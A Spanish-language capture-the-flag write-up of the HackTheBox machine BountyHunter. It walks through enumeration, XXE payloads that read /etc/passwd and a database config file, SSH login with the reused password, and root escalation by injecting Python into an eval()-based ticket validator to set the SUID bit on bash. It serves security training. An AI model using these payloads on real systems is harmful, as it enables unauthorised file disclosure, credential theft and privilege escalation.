+++
draft = false
date = 2026-12-13T01:30:54Z
title = "BountyHunter Machine - HackTheBox"
kind = "machine"
os = "Linux"
difficulty = "Easy"
description = "Writeup de BountyHunter (HTB, Easy): XXE para leer archivos y credenciales de la base de datos, reutilización de contraseña para acceder por SSH y escalada abusando de eval() en un validador de tickets ejecutado con sudo."
slug = ""
authors = []
tags = ["XXE", "PHP", "SUID"]
categories = []
externalLink = ""
series = []
+++

# Introducción

Bounty Hunter es una máquina Linux de HackTheBox de dificultad fácil. El acceso inicial se logra a través de un formulario web que procesa datos en formato XML, lo que permite explotar una vulnerabilidad de XML External Entity (XXE) para leer archivos arbitrarios del sistema, incluyendo credenciales de la base de datos reutilizadas por un usuario local. La escalada de privilegios se consigue abusando de un script de Python ejecutable con `sudo`, que valida tickets en formato Markdown usando `eval()` sin sanitizar su entrada, lo que permite ejecutar código arbitrario como `root`.

# Enumeración Nmap

Se realiza un escaneo de puertos abiertos:

```bash
sudo nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.129.95.166 -oG allPorts
```

El resultado del escaneo revela únicamente dos puertos abiertos, correspondientes al 22 y al 80. A continuación se realiza un escaneo de versiones y servicios sobre ambos puertos:

```bash
nmap -p22,80 -sCV 10.129.95.166 -oN portServices
```

```bash
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-12 18:24 -0500
Nmap scan report for 10.129.95.166
Host is up (0.15s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 d4:4c:f5:79:9a:79:a3:b0:f1:66:25:52:c9:53:1f:e1 (RSA)
|   256 a2:1e:67:61:8d:2f:7a:37:a7:ba:3b:51:08:e8:89:a6 (ECDSA)
|_  256 a5:75:16:d9:69:58:50:4a:14:11:7a:42:c1:b6:23:44 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Bounty Hunters
|_http-server-header: Apache/2.4.41 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 12.65 seconds
```

Del resultado solo obtenemos los servicios que corren detrás de los puertos; además confirmamos que `apache` está activo en el puerto 80.

Para profundizar el análisis utilizaremos `whatweb`, de la siguiente forma:

```bash
whatweb http://10.129.95.166
```

```bash
http://10.129.95.166 [200 OK] Apache[2.4.41], Bootstrap, Country[RESERVED][ZZ], HTML5, HTTPServer[Ubuntu Linux][Apache/2.4.41 (Ubuntu)], IP[10.129.95.166], JQuery, Script, Title[Bounty Hunters]
```

Del resultado no obtenemos ninguna información adicional relevante.

# Enumeración HTTP

Al ingresar a la página web nos encontramos con un sitio simple. Como apartado relevante, podemos ingresar a `/portal.php`, donde la página indica que el portal está bajo desarrollo y nos recomienda ir a `/log_submit.php`.

La estructura de la web es la siguiente:

<img alt="Captura de BountyHunter Machine: Estructura del sitio web" width="311" height="430" loading="lazy" decoding="async" src="/images/Pasted image 20261212203054.png">

Con esto confirmamos que el lenguaje en que está desarrollada la web es `PHP`.

Si nos dirigimos a `/log_submit.php`, vemos un formulario que nos permite escribir los parámetros `Exploit Title`, `CWE`, `CVSS Score` y `Bounty Reward ($)`.

Al enviar datos e interceptar la petición con `Burpsuite`, vemos que esta tiene la siguiente forma:

```http
POST /tracker_diRbPr00f314.php HTTP/1.1
Host: 10.129.95.166
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-Requested-With: XMLHttpRequest
Content-Length: 223
Origin: http://10.129.95.166
Connection: keep-alive
Referer: http://10.129.95.166/log_submit.php
Priority: u=0

data=PD94bWwgIHZlcnNpb249IjEuMCIgZW5jb2Rpbmc9IklTTy04ODU5LTEiPz4KCQk8YnVncmVwb3J0PgoJCTx0aXRsZT5leHBsb2l0PC90aXRsZT4KCQk8Y3dlPmN3ZTwvY3dlPgoJCTxjdnNzPmN2c3M8L2N2c3M%2BCgkJPHJld2FyZD4xMDAwPC9yZXdhcmQ%2BCgkJPC9idWdyZXBvcnQ%2B
```

La respuesta es la siguiente:

```http
If DB were ready, would have added:
<table>
  <tr>
    <td>Title:</td>
    <td>exploit</td>
  </tr>
  <tr>
    <td>CWE:</td>
    <td>cwe</td>
  </tr>
  <tr>
    <td>Score:</td>
    <td>cvss</td>
  </tr>
  <tr>
    <td>Reward:</td>
    <td>1000</td>
  </tr>
</table>
```

Vemos que los valores que introdujimos se reflejan en la respuesta. Si analizamos los datos enviados en la petición y les aplicamos `url-decode` y `base64 decode`, obtenemos lo siguiente:

```xml
<?xml  version="1.0" encoding="ISO-8859-1"?>
		<bugreport>
		<title>exploit</title>
		<cwe>cwe</cwe>
		<cvss>cvss</cvss>
		<reward>1000</reward>
		</bugreport>
```

# LFI via XXE

Para leer archivos mediante el `XXE`, podemos utilizar el siguiente payload, que lee el archivo indicado y, para evitar problemas con caracteres especiales, lo codifica en base64:

```xml
<?xml  version="1.0" encoding="ISO-8859-1"?><!DOCTYPE cwe [ <!ENTITY company SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd"> ]>
                <bugreport>
                <title>exploit</title>
                <cwe>&company;</cwe>
                <cvss>cvss</cvss>
                <reward>1000</reward>
                </bugreport>
```

Luego de aplicar `base64 encode` y `url encode` al payload, este queda así:

```bash
PD94bWwgIHZlcnNpb249IjEuMCIgZW5jb2Rpbmc9IklTTy04ODU5LTEiPz48IURPQ1RZUEUgY3dlIFsgPCFFTlRJVFkgY29tcGFueSBTWVNURU0gInBocDovL2ZpbHRlci9jb252ZXJ0LmJhc2U2NC1lbmNvZGUvcmVzb3VyY2U9L2V0Yy9wYXNzd2QiPiBdPgogICAgICAgICAgICAgICAgPGJ1Z3JlcG9ydD4KICAgICAgICAgICAgICAgIDx0aXRsZT5leHBsb2l0PC90aXRsZT4KICAgICAgICAgICAgICAgIDxjd2U%2bJmNvbXBhbnk7PC9jd2U%2bCiAgICAgICAgICAgICAgICA8Y3Zzcz5jdnNzPC9jdnNzPgogICAgICAgICAgICAgICAgPHJld2FyZD4xMDAwPC9yZXdhcmQ%2bCiAgICAgICAgICAgICAgICA8L2J1Z3JlcG9ydD4%3d
```

Al enviarlo a la web en el parámetro `data`, obtenemos la siguiente respuesta:

```html
If DB were ready, would have added:
<table>
  <tr>
    <td>Title:</td>
    <td>exploit</td>
  </tr>
  <tr>
    <td>CWE:</td>
    <td>cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaApkYWVtb246eDoxOjE6ZGFlbW9uOi91c3Ivc2JpbjovdXNyL3NiaW4vbm9sb2dpbgpiaW46eDoyOjI6YmluOi9iaW46L3Vzci9zYmluL25vbG9naW4Kc3lzOng6MzozOnN5czovZGV2Oi91c3Ivc2Jpbi9ub2xvZ2luCnN5bmM6eDo0OjY1NTM0OnN5bmM6L2JpbjovYmluL3N5bmMKZ2FtZXM6eDo1OjYwOmdhbWVzOi91c3IvZ2FtZXM6L3Vzci9zYmluL25vbG9naW4KbWFuOng6NjoxMjptYW46L3Zhci9jYWNoZS9tYW46L3Vzci9zYmluL25vbG9naW4KbHA6eDo3Ojc6bHA6L3Zhci9zcG9vbC9scGQ6L3Vzci9zYmluL25vbG9naW4KbWFpbDp4Ojg6ODptYWlsOi92YXIvbWFpbDovdXNyL3NiaW4vbm9sb2dpbgpuZXdzOng6OTo5Om5ld3M6L3Zhci9zcG9vbC9uZXdzOi91c3Ivc2Jpbi9ub2xvZ2luCnV1Y3A6eDoxMDoxMDp1dWNwOi92YXIvc3Bvb2wvdXVjcDovdXNyL3NiaW4vbm9sb2dpbgpwcm94eTp4OjEzOjEzOnByb3h5Oi9iaW46L3Vzci9zYmluL25vbG9naW4Kd3d3LWRhdGE6eDozMzozMzp3d3ctZGF0YTovdmFyL3d3dzovdXNyL3NiaW4vbm9sb2dpbgpiYWNrdXA6eDozNDozNDpiYWNrdXA6L3Zhci9iYWNrdXBzOi91c3Ivc2Jpbi9ub2xvZ2luCmxpc3Q6eDozODozODpNYWlsaW5nIExpc3QgTWFuYWdlcjovdmFyL2xpc3Q6L3Vzci9zYmluL25vbG9naW4KaXJjOng6Mzk6Mzk6aXJjZDovdmFyL3J1bi9pcmNkOi91c3Ivc2Jpbi9ub2xvZ2luCmduYXRzOng6NDE6NDE6R25hdHMgQnVnLVJlcG9ydGluZyBTeXN0ZW0gKGFkbWluKTovdmFyL2xpYi9nbmF0czovdXNyL3NiaW4vbm9sb2dpbgpub2JvZHk6eDo2NTUzNDo2NTUzNDpub2JvZHk6L25vbmV4aXN0ZW50Oi91c3Ivc2Jpbi9ub2xvZ2luCnN5c3RlbWQtbmV0d29yazp4OjEwMDoxMDI6c3lzdGVtZCBOZXR3b3JrIE1hbmFnZW1lbnQsLCw6L3J1bi9zeXN0ZW1kOi91c3Ivc2Jpbi9ub2xvZ2luCnN5c3RlbWQtcmVzb2x2ZTp4OjEwMToxMDM6c3lzdGVtZCBSZXNvbHZlciwsLDovcnVuL3N5c3RlbWQ6L3Vzci9zYmluL25vbG9naW4Kc3lzdGVtZC10aW1lc3luYzp4OjEwMjoxMDQ6c3lzdGVtZCBUaW1lIFN5bmNocm9uaXphdGlvbiwsLDovcnVuL3N5c3RlbWQ6L3Vzci9zYmluL25vbG9naW4KbWVzc2FnZWJ1czp4OjEwMzoxMDY6Oi9ub25leGlzdGVudDovdXNyL3NiaW4vbm9sb2dpbgpzeXNsb2c6eDoxMDQ6MTEwOjovaG9tZS9zeXNsb2c6L3Vzci9zYmluL25vbG9naW4KX2FwdDp4OjEwNTo2NTUzNDo6L25vbmV4aXN0ZW50Oi91c3Ivc2Jpbi9ub2xvZ2luCnRzczp4OjEwNjoxMTE6VFBNIHNvZnR3YXJlIHN0YWNrLCwsOi92YXIvbGliL3RwbTovYmluL2ZhbHNlCnV1aWRkOng6MTA3OjExMjo6L3J1bi91dWlkZDovdXNyL3NiaW4vbm9sb2dpbgp0Y3BkdW1wOng6MTA4OjExMzo6L25vbmV4aXN0ZW50Oi91c3Ivc2Jpbi9ub2xvZ2luCmxhbmRzY2FwZTp4OjEwOToxMTU6Oi92YXIvbGliL2xhbmRzY2FwZTovdXNyL3NiaW4vbm9sb2dpbgpwb2xsaW5hdGU6eDoxMTA6MTo6L3Zhci9jYWNoZS9wb2xsaW5hdGU6L2Jpbi9mYWxzZQpzc2hkOng6MTExOjY1NTM0OjovcnVuL3NzaGQ6L3Vzci9zYmluL25vbG9naW4Kc3lzdGVtZC1jb3JlZHVtcDp4Ojk5OTo5OTk6c3lzdGVtZCBDb3JlIER1bXBlcjovOi91c3Ivc2Jpbi9ub2xvZ2luCmRldmVsb3BtZW50Ong6MTAwMDoxMDAwOkRldmVsb3BtZW50Oi9ob21lL2RldmVsb3BtZW50Oi9iaW4vYmFzaApseGQ6eDo5OTg6MTAwOjovdmFyL3NuYXAvbHhkL2NvbW1vbi9seGQ6L2Jpbi9mYWxzZQp1c2JtdXg6eDoxMTI6NDY6dXNibXV4IGRhZW1vbiwsLDovdmFyL2xpYi91c2JtdXg6L3Vzci9zYmluL25vbG9naW4K</td>
  </tr>
  <tr>
    <td>Score:</td>
    <td>cvss</td>
  </tr>
  <tr>
    <td>Reward:</td>
    <td>1000</td>
  </tr>
</table>
```

Al decodificar con `base64 -d`, obtenemos el contenido de `/etc/passwd`, del cual destacamos las siguientes líneas:

```bash
root:x:0:0:root:/root:/bin/bash
sshd:x:111:65534::/run/sshd:/usr/sbin/nologin
development:x:1000:1000:Development:/home/development:/bin/bash
```

Para encontrar otros archivos interesantes, hacemos un fuzzing de archivos `.php` con el siguiente comando:

```bash
ffuf -u http://10.129.95.166/FUZZ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -mc all -e .php -fc 404 -fs 25169
```

```bash

 :: Method           : GET
 :: URL              : http://10.129.95.166/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
 :: Extensions       : .php 
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: all
 :: Filter           : Response status: 404
 :: Filter           : Response size: 25169
________________________________________________

resources               [Status: 301, Size: 318, Words: 20, Lines: 10, Duration: 152ms]
.php                    [Status: 403, Size: 278, Words: 20, Lines: 10, Duration: 3097ms]
assets                  [Status: 301, Size: 315, Words: 20, Lines: 10, Duration: 154ms]
portal.php              [Status: 200, Size: 125, Words: 11, Lines: 6, Duration: 152ms]
css                     [Status: 301, Size: 312, Words: 20, Lines: 10, Duration: 152ms]
db.php                  [Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 154ms]
js                      [Status: 301, Size: 311, Words: 20, Lines: 10, Duration: 150ms]
```

Encontramos `db.php`, lo cual resulta interesante ya que podría contener credenciales de la base de datos. Usamos nuevamente el `XXE` para leerlo:

```xml
<?xml  version="1.0" encoding="ISO-8859-1"?><!DOCTYPE cwe [ <!ENTITY company SYSTEM "php://filter/convert.base64-encode/resource=db.php"> ]>
                <bugreport>
                <title>exploit</title>
                <cwe>&company;</cwe>
                <cvss>cvss</cvss>
                <reward>1000</reward>
                </bugreport>
```

Obtenemos el archivo codificado en base64, por lo que con el siguiente comando lo decodificamos y lo guardamos como `db.php`:

```bash
echo -n 'PD9waHAKLy8gVE9ETyAtPiBJbXBsZW1lbnQgbG9naW4gc3lzdGVtIHdpdGggdGhlIGRhdGFiYXNlLgokZGJzZXJ2ZXIgPSAibG9jYWxob3N0IjsKJGRibmFtZSA9ICJib3VudHkiOwokZGJ1c2VybmFtZSA9ICJhZG1pbiI7CiRkYnBhc3N3b3JkID0gIm0xOVJvQVUwaFA0MUExc1RzcTZLIjsKJHRlc3R1c2VyID0gInRlc3QiOwo/Pgo=' | base64 -d > db.php
```

Al leer el archivo encontramos las siguientes credenciales:

```php
<?php
// TODO -> Implement login system with the database.
$dbserver = "localhost";
$dbname = "bounty";
$dbusername = "admin";
$dbpassword = "m19RoAU0hP41A1sTsq6K";
$testuser = "test";
?>
```

Probamos si esta contraseña se reutiliza con los usuarios locales de la máquina víctima. Como vimos antes, existen los usuarios `development` y `root`:

```bash
ssh development@10.129.95.166
```

Nos conectamos exitosamente y podemos leer `user.txt`:

```bash
The list of available updates is more than a week old.
To check for new updates run: sudo apt update

Last login: Wed Jul 21 12:04:13 2021 from 10.10.14.8
development@bountyhunter:~$ ls
contract.txt  user.txt
development@bountyhunter:~$ cat user.txt
6b89f25503e90f21d337d62be39e37cb
```

# Escalada de privilegios

Para escalar privilegios ejecutamos `sudo -l` y vemos los siguientes permisos:

```bash
Matching Defaults entries for development on bountyhunter:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User development may run the following commands on bountyhunter:
    (root) NOPASSWD: /usr/bin/python3.8 /opt/skytrain_inc/ticketValidator.py
```

Podemos ejecutar un script específico de Python 3.8 como `root`:

```bash
#Skytrain Inc Ticket Validation System 0.1
#Do not distribute this file.

def load_file(loc):
    if loc.endswith(".md"):
        return open(loc, 'r')
    else:
        print("Wrong file type.")
        exit()

def evaluate(ticketFile):
    #Evaluates a ticket to check for ireggularities.
    code_line = None
    for i,x in enumerate(ticketFile.readlines()):
        if i == 0:
            if not x.startswith("# Skytrain Inc"):
                return False
            continue
        if i == 1:
            if not x.startswith("## Ticket to "):
                return False
            print(f"Destination: {' '.join(x.strip().split(' ')[3:])}")
            continue

        if x.startswith("__Ticket Code:__"):
            code_line = i+1
            continue

        if code_line and i == code_line:
            if not x.startswith("**"):
                return False
            ticketCode = x.replace("**", "").split("+")[0]
            if int(ticketCode) % 7 == 4:
                validationNumber = eval(x.replace("**", ""))
                if validationNumber > 100:
                    return True
                else:
                    return False
    return False

def main():
    fileName = input("Please enter the path to the ticket file.\n")
    ticket = load_file(fileName)
    #DEBUG print(ticket)
    result = evaluate(ticket)
    if (result):
        print("Valid ticket.")
    else:
        print("Invalid ticket.")
    ticket.close

main()
```

El script valida tickets en formato Markdown comprobando su estructura y un código matemático. Es vulnerable porque utiliza `eval()` para ejecutar directamente el contenido del ticket sin sanitizarlo, lo que permite inyectar y ejecutar código Python arbitrario.

Por lo tanto, si creamos un ticket malicioso tenemos una vía de ejecución de comandos como `root`. En el directorio `/opt/skytrain_inc/invalid_tickets/` encontramos ejemplos de tickets inválidos:

```bash
# Skytrain Inc
## Ticket to New Haven
__Ticket Code:__
**31+410+86**
##Issued: 2021/04/06
#End Ticket
```

Basándonos en esta estructura, creamos el siguiente ticket en `/tmp/`:

```bash
nano /tmp/1.md

# Skytrain Inc
## Ticket to New Haven
__Ticket Code:__
**32+__import__('os').system('chmod u+s /bin/bash')+110**
##Issued: 2021/04/06
#End Ticket
```

Ahora ejecutamos el script con `sudo`, indicando la ruta absoluta del ticket:

```bash
sudo /usr/bin/python3.8 /opt/skytrain_inc/ticketValidator.py
Please enter the path to the ticket file.
/tmp/1.md
Destination: New Haven
Valid ticket.
```

Con esto, comprobamos si `bash` quedó con el bit SUID activado:

```bash
ls -la /bin/bash
-rwsr-xr-x 1 root root 1183448 Jun 18  2020 /bin/bash
```

Ahora podemos ejecutar `bash -p` y leer `root.txt`:

```bash
development@bountyhunter:/tmp$ bash -p
bash-5.0# id
uid=1000(development) gid=1000(development) euid=0(root) groups=1000(development)
bash-5.0# cat /root/root.txt
fe9b0d2cf99d90ec792961ace45a7122
```

# Conclusiones

En Bounty Hunter, la vulnerabilidad clave está en un formulario de reporte de bugs que procesa su entrada como XML sin restringir entidades externas, lo que permite un ataque XXE para leer archivos arbitrarios del sistema. Explotando este fallo con el filtro `php://filter/convert.base64-encode`, se logra extraer tanto `/etc/passwd` como el código fuente de `db.php`, que expone una contraseña de base de datos reutilizada por el usuario `development`, permitiendo el acceso inicial por SSH.

La escalada a `root` se apoya en un script de validación de tickets que el usuario puede ejecutar con `sudo`: al usar `eval()` sobre el contenido del ticket sin validarlo adecuadamente, basta con construir un ticket cuyo "código" sea en realidad una expresión Python que otorgue el bit SUID a `bash`, obteniendo así una shell con privilegios de `root`.

En resumen, la máquina pone a prueba la explotación de XXE para lectura de archivos, la reutilización de credenciales entre servicios y la identificación de un uso inseguro de `eval()` en scripts privilegiados.
